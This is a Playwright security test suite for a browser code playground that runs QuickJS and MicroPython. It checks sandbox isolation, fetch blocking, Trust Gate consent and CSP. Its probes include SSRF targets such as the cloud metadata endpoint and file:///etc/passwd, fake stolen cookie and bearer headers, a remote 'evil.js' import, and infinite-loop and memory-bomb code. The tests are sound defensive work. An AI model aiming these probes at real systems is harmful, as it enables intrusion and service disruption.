import { buildCurrentUrl } from "@glyphide/url-migration/build-url";
import type { BrowserContext, Page, Route, Worker } from "@playwright/test";
import { expect, test } from "@playwright/test";
import type { ErrorGuardHandle } from "./helpers.ts";
import {
  attachStrictErrorGuards,
  clickClearOutput,
  clickRunAndWait,
  disableAutoRun,
  getOutputSection,
  RUN_BUTTON_NAME,
  replaceEditorCode,
  STOP_BUTTON_NAME,
  switchToMicroPython,
  waitForEngineReady,
} from "./helpers.ts";

const it = test;

const PUBLIC_ECHO_URL = "https://api.example.com/echo";
const PUBLIC_DYNAMIC_IMPORT_URL = "https://api.example.com/evil.js";
const TRUST_GATE_PROBE_URL = "https://api.example.com/trust-gate-probe";
const BLOCKED_TARGETS = [
  "http://127.0.0.1:8080/secret",
  "http://169.254.169.254/latest/meta-data/",
  "http://10.0.0.1/admin",
  "file:///etc/passwd",
] as const;

const REQUIRED_CSP_DIRECTIVES = [
  "default-src 'self'",
  "script-src 'self' 'wasm-unsafe-eval'",
  "style-src 'self' 'unsafe-inline'",
  "worker-src 'self'",
  "img-src 'self' data: blob:",
  "font-src 'self'",
  "connect-src 'self' https: http:",
  "object-src 'none'",
  "base-uri 'self'",
] as const;

interface CspViolationRecord {
  blockedURI: string;
  effectiveDirective: string;
  violatedDirective: string;
}

interface CspAuditWindow {
  __glyphideCspViolations?: CspViolationRecord[];
}

const CORS_HEADERS = {
  "access-control-allow-headers": "*",
  "access-control-allow-methods": "GET, POST, OPTIONS",
  "access-control-allow-origin": "*",
  "access-control-expose-headers": "*",
};

interface RecordedRequest {
  headers: Record<string, string>;
  method: string;
  url: string;
}

function expectZeroBrowserErrors(errors: ErrorGuardHandle): void {
  const snapshot = errors.getSnapshot();
  errors.detach();
  expect(snapshot).toEqual({
    consoleErrors: [],
    failedRequests: [],
    httpErrors: [],
    pageErrors: [],
  });
}

async function installCspViolationListener(page: Page): Promise<void> {
  await page.addInitScript(() => {
    const auditWindow = window as unknown as CspAuditWindow;
    auditWindow.__glyphideCspViolations = [];
    document.addEventListener("securitypolicyviolation", (event) => {
      auditWindow.__glyphideCspViolations?.push({
        blockedURI: event.blockedURI,
        effectiveDirective: event.effectiveDirective,
        violatedDirective: event.violatedDirective,
      });
    });
  });
}

async function readCspViolations(page: Page): Promise<CspViolationRecord[]> {
  return await page.evaluate(
    () => (window as unknown as CspAuditWindow).__glyphideCspViolations ?? []
  );
}

function isBlockedTargetUrl(url: string): boolean {
  return (
    url.startsWith("http://127.0.0.1:8080/") ||
    url.startsWith("http://169.254.169.254/") ||
    url.startsWith("http://10.0.0.1/") ||
    url.startsWith("file://")
  );
}

async function fulfillCorsPreflight(route: Route): Promise<void> {
  await route.fulfill({
    headers: CORS_HEADERS,
    status: 204,
  });
}

async function setupNetworkAuditRoutes(
  context: BrowserContext,
  page: Page,
  echoUrl: string
): Promise<{
  blockedRequests: string[];
  publicRequests: RecordedRequest[];
}> {
  const blockedRequests: string[] = [];
  const publicRequests: RecordedRequest[] = [];

  page.on("request", (request) => {
    const url = request.url();
    if (isBlockedTargetUrl(url)) {
      blockedRequests.push(url);
    }
  });

  await context.route("**/*", async (route) => {
    const request = route.request();
    const url = request.url();

    if (isBlockedTargetUrl(url)) {
      blockedRequests.push(url);
      await route.abort("blockedbyclient");
      return;
    }

    if (url === echoUrl) {
      if (request.method() === "OPTIONS") {
        await fulfillCorsPreflight(route);
        return;
      }
      publicRequests.push({
        headers: request.headers(),
        method: request.method(),
        url,
      });
      await route.fulfill({
        body: JSON.stringify({ ok: true }),
        contentType: "application/json",
        headers: {
          ...CORS_HEADERS,
          "set-cookie": "session=stolen; HttpOnly",
          "set-cookie2": "legacy=stolen",
        },
        status: 200,
      });
      return;
    }

    await route.continue();
  });

  return { blockedRequests, publicRequests };
}

function assertSensitiveHeadersStripped(
  publicRequests: RecordedRequest[],
  expectedUrl: string
): void {
  expect(publicRequests).toHaveLength(1);
  const [request] = publicRequests;
  expect(request?.url).toBe(expectedUrl);
  expect(request?.method).toBe("POST");
  expect(request?.headers["x-custom"]).toBe("safe-value");
  expect(request?.headers.cookie).toBeUndefined();
  expect(request?.headers.authorization).toBeUndefined();
  expect(request?.headers["proxy-authorization"]).toBeUndefined();
}

async function interruptAndRecoverMicroPython(
  page: Page,
  workerEvents: Worker[],
  probeCode: string,
  recoveryMarker: string,
  forbiddenOutput: string
): Promise<void> {
  const workersBeforeRun = workerEvents.length;

  await clickClearOutput(page);
  await replaceEditorCode(page, probeCode);
  await page.getByRole("button", { name: RUN_BUTTON_NAME }).click();

  const stopButton = page.getByRole("button", { name: STOP_BUTTON_NAME });
  await expect(stopButton).toBeVisible({ timeout: 10_000 });
  await stopButton.click();

  await expect(
    getOutputSection(page).getByText("Execution interrupted")
  ).toBeVisible({ timeout: 15_000 });
  await expect(getOutputSection(page).getByText(forbiddenOutput)).toBeHidden();
  await waitForEngineReady(page);
  expect(workerEvents.length).toBeGreaterThan(workersBeforeRun);

  await clickClearOutput(page);
  await replaceEditorCode(page, `print("${recoveryMarker}")`);
  await clickRunAndWait(page);
}

test.describe("Glyphide real-browser security suite", () => {
  it("isolates MicroPython import js from real WorkerGlobalScope APIs", async ({
    page,
  }) => {
    await disableAutoRun(page);
    const errors = attachStrictErrorGuards(page);

    await page.goto("/");
    await waitForEngineReady(page);
    await switchToMicroPython(page);
    await clickClearOutput(page);

    const probeCode = [
      "import js",
      "attrs = (",
      '    "indexedDB", "caches", "BroadcastChannel", "navigator", "Worker",',
      '    "XMLHttpRequest", "fetch", "postMessage", "Function", "eval", "Reflect",',
      '    "localStorage", "self", "globalThis", "__micropython_fetch_sync",',
      ")",
      "dir_entries = dir(js)",
      "exposed = []",
      "for name in attrs:",
      "    try:",
      "        getattr(js, name)",
      "        exposed.append(name)",
      "    except AttributeError:",
      "        pass",
      "if dir_entries or exposed:",
      '    print("EXPOSED:", dir_entries, exposed)',
      "else:",
      '    print("MP_JS_ISOLATED_OK")',
    ].join("\n");

    await replaceEditorCode(page, probeCode);
    await clickRunAndWait(page);

    await expect(
      getOutputSection(page).getByText("MP_JS_ISOLATED_OK")
    ).toBeVisible();
    await expect(getOutputSection(page).getByText("EXPOSED:")).toBeHidden();
    expectZeroBrowserErrors(errors);
  });

  it("exposes no host Worker globals in QuickJS and rejects remote dynamic import()", async ({
    context,
    page,
  }) => {
    await disableAutoRun(page);
    const errors = attachStrictErrorGuards(page);
    const dynamicImportRequests: string[] = [];

    await context.route(PUBLIC_DYNAMIC_IMPORT_URL, async (route) => {
      dynamicImportRequests.push(route.request().url());
      await route.abort("blockedbyclient");
    });

    await page.goto("/");
    await waitForEngineReady(page);
    await clickClearOutput(page);

    const probeCode = [
      "const hostGlobals = [",
      '  "indexedDB", "caches", "BroadcastChannel", "navigator", "Worker",',
      '  "XMLHttpRequest", "postMessage", "localStorage", "self",',
      '  "importScripts", "process", "require", "Buffer",',
      "];",
      "const exposed = [];",
      "for (const name of hostGlobals) {",
      "  if (globalThis[name] !== undefined) exposed.push('globalThis.' + name);",
      "  if (new Function('return globalThis')()[name] !== undefined) exposed.push('Function.' + name);",
      "  if ((0, eval)('globalThis')[name] !== undefined) exposed.push('eval.' + name);",
      "}",
      `import("${PUBLIC_DYNAMIC_IMPORT_URL}")`,
      '  .then(() => console.log("VULNERABILITY: dynamic import succeeded"))',
      "  .catch((error) => {",
      "    if (exposed.length > 0) {",
      '      console.log("VULNERABILITY: exposed", exposed.join(","));',
      "    } else {",
      '      console.log("QJS_ISOLATED_OK", error && error.message);',
      "    }",
      "  });",
    ].join("\n");

    await replaceEditorCode(page, probeCode);
    await clickRunAndWait(page);

    await expect(
      getOutputSection(page).getByText("QJS_ISOLATED_OK", { exact: false })
    ).toBeVisible();
    await expect(
      getOutputSection(page).getByText("VULNERABILITY:", { exact: false })
    ).toBeHidden();
    expect(dynamicImportRequests).toEqual([]);
    expectZeroBrowserErrors(errors);
  });

  it("blocks private, metadata, and file:// fetch targets in QuickJS and strips sensitive headers", async ({
    context,
    page,
  }) => {
    await disableAutoRun(page);
    const errors = attachStrictErrorGuards(page);
    const { blockedRequests, publicRequests } = await setupNetworkAuditRoutes(
      context,
      page,
      PUBLIC_ECHO_URL
    );

    await page.goto("/");
    await waitForEngineReady(page);
    await clickClearOutput(page);

    const probeCode = [
      `const targets = ${JSON.stringify(BLOCKED_TARGETS)};`,
      "const failures = [];",
      "async function runProbe() {",
      "  for (const url of targets) {",
      "    try {",
      "      const res = await fetch(url);",
      '      failures.push("ALLOWED:" + url + ":" + res.status);',
      "    } catch (error) {",
      "      const message = String((error && error.message) || error).toLowerCase();",
      '      if (!message.includes("blocked by fetch network policy")) {',
      '        failures.push("WRONG_ERROR:" + url + ":" + message);',
      "      }",
      "    }",
      "  }",
      `  const res = await fetch("${PUBLIC_ECHO_URL}", {`,
      '    method: "POST",',
      "    headers: {",
      '      "Content-Type": "application/json",',
      '      "Cookie": "session=stolen-token",',
      '      "Authorization": "Bearer leaked",',
      '      "Proxy-Authorization": "Basic leaked",',
      '      "X-Custom": "safe-value",',
      "    },",
      "    body: JSON.stringify({ probe: true }),",
      "  });",
      "  if (res.status !== 200) {",
      '    failures.push("ECHO_STATUS:" + res.status);',
      "  }",
      '  if (res.headers.get("set-cookie") || res.headers.get("set-cookie2")) {',
      '    failures.push("SET_COOKIE_EXPOSED");',
      "  }",
      '  console.log(failures.length === 0 ? "QJS_NETWORK_POLICY_OK" : "FAILURES:" + failures.join("|"));',
      "}",
      "runProbe();",
    ].join("\n");

    await replaceEditorCode(page, probeCode);
    await clickRunAndWait(page);

    await expect(
      getOutputSection(page).getByText("QJS_NETWORK_POLICY_OK", {
        exact: false,
      })
    ).toBeVisible();
    await expect(
      getOutputSection(page).getByText("FAILURES:", { exact: false })
    ).toBeHidden();
    expect(blockedRequests).toEqual([]);
    assertSensitiveHeadersStripped(publicRequests, PUBLIC_ECHO_URL);
    expectZeroBrowserErrors(errors);
  });

  it("blocks private, metadata, and file:// requests in MicroPython and strips sensitive headers", async ({
    context,
    page,
  }) => {
    await disableAutoRun(page);
    const errors = attachStrictErrorGuards(page);
    const { blockedRequests, publicRequests } = await setupNetworkAuditRoutes(
      context,
      page,
      PUBLIC_ECHO_URL
    );

    await page.goto("/");
    await waitForEngineReady(page);
    await switchToMicroPython(page);
    await clickClearOutput(page);

    const probeCode = [
      "import requests",
      `targets = (${BLOCKED_TARGETS.map((target) => JSON.stringify(target)).join(", ")})`,
      "failures = []",
      "for url in targets:",
      "    try:",
      "        res = requests.get(url)",
      '        failures.append(f"ALLOWED:{url}:{res.status_code}")',
      "    except Exception as err:",
      '        if "blocked by fetch network policy" not in str(err).lower():',
      '            failures.append(f"WRONG_ERROR:{url}:{err}")',
      "res = requests.post(",
      `    ${JSON.stringify(PUBLIC_ECHO_URL)},`,
      "    headers={",
      '        "Cookie": "session=stolen-token",',
      '        "Authorization": "Bearer leaked",',
      '        "Proxy-Authorization": "Basic leaked",',
      '        "X-Custom": "safe-value",',
      "    },",
      '    json={"probe": True},',
      ")",
      "if res.status_code != 200:",
      '    failures.append(f"ECHO_STATUS:{res.status_code}")',
      'if "set-cookie" in res.headers or "set-cookie2" in res.headers:',
      '    failures.append("SET_COOKIE_EXPOSED")',
      'print("MP_NETWORK_POLICY_OK" if not failures else "FAILURES:" + "|".join(failures))',
    ].join("\n");

    await replaceEditorCode(page, probeCode);
    await clickRunAndWait(page);

    await expect(
      getOutputSection(page).getByText("MP_NETWORK_POLICY_OK")
    ).toBeVisible();
    await expect(getOutputSection(page).getByText("FAILURES:")).toBeHidden();
    expect(blockedRequests).toEqual([]);
    assertSensitiveHeadersStripped(publicRequests, PUBLIC_ECHO_URL);
    expectZeroBrowserErrors(errors);
  });

  it("interrupts a MicroPython infinite loop via Worker.terminate() and recovers", async ({
    page,
  }) => {
    await disableAutoRun(page);
    const errors = attachStrictErrorGuards(page);
    const workerEvents: Worker[] = [];
    page.on("worker", (worker) => workerEvents.push(worker));

    await page.goto("/");
    await waitForEngineReady(page);
    await switchToMicroPython(page);

    const infiniteLoopCode = [
      "i = 0",
      "while True:",
      "    i += 1",
      'print("UNREACHABLE_INFINITE_LOOP")',
    ].join("\n");

    await interruptAndRecoverMicroPython(
      page,
      workerEvents,
      infiniteLoopCode,
      "MP_LOOP_RECOVERED_OK",
      "UNREACHABLE_INFINITE_LOOP"
    );
    await expect(
      getOutputSection(page).getByText("MP_LOOP_RECOVERED_OK")
    ).toBeVisible();
    expectZeroBrowserErrors(errors);
  });

  it("interrupts a MicroPython dictionary memory bomb via Worker.terminate() and recovers", async ({
    page,
  }) => {
    await disableAutoRun(page);
    const errors = attachStrictErrorGuards(page);
    const workerEvents: Worker[] = [];
    page.on("worker", (worker) => workerEvents.push(worker));

    await page.goto("/");
    await waitForEngineReady(page);
    await switchToMicroPython(page);

    const dictBombCode = [
      "bomb = {}",
      "for i in range(50_000):",
      "    bomb[i] = str(i) * 2048",
      'print("UNREACHABLE_DICT_BOMB")',
    ].join("\n");

    await interruptAndRecoverMicroPython(
      page,
      workerEvents,
      dictBombCode,
      "MP_DICT_BOMB_RECOVERED_OK",
      "UNREACHABLE_DICT_BOMB"
    );
    await expect(
      getOutputSection(page).getByText("MP_DICT_BOMB_RECOVERED_OK")
    ).toBeVisible();
    expectZeroBrowserErrors(errors);
  });

  it("blocks engine initialization, execution, and outbound requests until Trust Gate is granted", async ({
    baseURL,
    context,
    page,
  }) => {
    const errors = attachStrictErrorGuards(page);
    const workerEvents: Worker[] = [];
    const probeRequests: string[] = [];

    page.on("worker", (worker) => workerEvents.push(worker));

    await context.route(TRUST_GATE_PROBE_URL, async (route) => {
      if (route.request().method() === "OPTIONS") {
        await fulfillCorsPreflight(route);
        return;
      }
      probeRequests.push(route.request().url());
      await route.fulfill({
        body: JSON.stringify({ ok: true }),
        contentType: "application/json",
        headers: CORS_HEADERS,
        status: 200,
      });
    });

    const sharedUrl = buildCurrentUrl(
      {
        code: [
          'console.log("TRUST_GATE_EXECUTED");',
          `fetch("${TRUST_GATE_PROBE_URL}").then(() => console.log("TRUST_GATE_FETCH_OK"));`,
        ].join("\n"),
        engine: "quickjs",
        language: "javascript",
        name: "Untrusted Share",
      },
      `${baseURL ?? "http://127.0.0.1:4173"}/`
    );
    expect(sharedUrl.warning).toBeNull();

    await page.goto(sharedUrl.url);

    const trustDialog = page.getByRole("dialog");
    await expect(trustDialog).toBeVisible();
    await expect(trustDialog.getByText("Trust Required")).toBeVisible();

    // Give deferred engine initialization frames time to run if the Trust Gate failed to block them.
    await page.waitForTimeout(500);

    expect(workerEvents).toHaveLength(0);
    expect(probeRequests).toEqual([]);
    await expect(
      getOutputSection(page).getByText("Engine ready.")
    ).toBeHidden();
    await expect(
      getOutputSection(page).getByText("TRUST_GATE_EXECUTED", { exact: false })
    ).toBeHidden();

    await trustDialog
      .getByRole("button", { exact: true, name: "Trust" })
      .click();
    await expect(trustDialog).toBeHidden();
    await waitForEngineReady(page);
    expect(workerEvents.length).toBeGreaterThanOrEqual(1);

    await clickRunAndWait(page);
    await expect(
      getOutputSection(page).getByText("TRUST_GATE_EXECUTED", { exact: false })
    ).toBeVisible();
    await expect(
      getOutputSection(page).getByText("TRUST_GATE_FETCH_OK", { exact: false })
    ).toBeVisible();
    expect(probeRequests).toEqual([TRUST_GATE_PROBE_URL]);
    expectZeroBrowserErrors(errors);
  });

  it("enforces strict production CSP with zero violations across load, editing, engines, PWA, and public fetch", async ({
    context,
    page,
  }) => {
    await disableAutoRun(page);
    await installCspViolationListener(page);
    const errors = attachStrictErrorGuards(page);
    const { publicRequests } = await setupNetworkAuditRoutes(
      context,
      page,
      PUBLIC_ECHO_URL
    );

    await page.goto("/");
    await waitForEngineReady(page);

    const cspContent = await page.evaluate(
      () =>
        document
          .querySelector('meta[http-equiv="Content-Security-Policy"]')
          ?.getAttribute("content") ?? null
    );
    expect(cspContent).not.toBeNull();
    const actualDirectives = (cspContent ?? "")
      .split(";")
      .map((directive) => directive.trim())
      .filter((directive) => directive.length > 0);
    expect(actualDirectives).toEqual([...REQUIRED_CSP_DIRECTIVES]);

    const serviceWorkerState = await page.evaluate(async () => {
      if (!("serviceWorker" in navigator)) {
        return "unsupported";
      }
      const registration = await navigator.serviceWorker.ready;
      return registration.active?.state ?? "pending";
    });
    expect(["activating", "activated"]).toContain(serviceWorkerState);

    await clickClearOutput(page);
    await replaceEditorCode(
      page,
      [
        'const marker = "CSP_CM_EDIT_OK";',
        `fetch("${PUBLIC_ECHO_URL}", { method: "POST", headers: { "X-Custom": "safe-value" }, body: JSON.stringify({ probe: true }) })`,
        "  .then((res) => res.json())",
        '  .then((body) => console.log(marker + ":QJS_CSP_FETCH_OK:" + body.ok));',
      ].join("\n")
    );
    await clickRunAndWait(page);
    await expect(
      getOutputSection(page).getByText("CSP_CM_EDIT_OK:QJS_CSP_FETCH_OK:true", {
        exact: false,
      })
    ).toBeVisible();
    expect(publicRequests).toHaveLength(1);

    await switchToMicroPython(page);
    await clickClearOutput(page);
    await replaceEditorCode(page, 'print("MP_CSP_EXEC_OK")');
    await clickRunAndWait(page);
    await expect(
      getOutputSection(page).getByText("MP_CSP_EXEC_OK")
    ).toBeVisible();

    expect(await readCspViolations(page)).toEqual([]);
    expectZeroBrowserErrors(errors);
  });
});
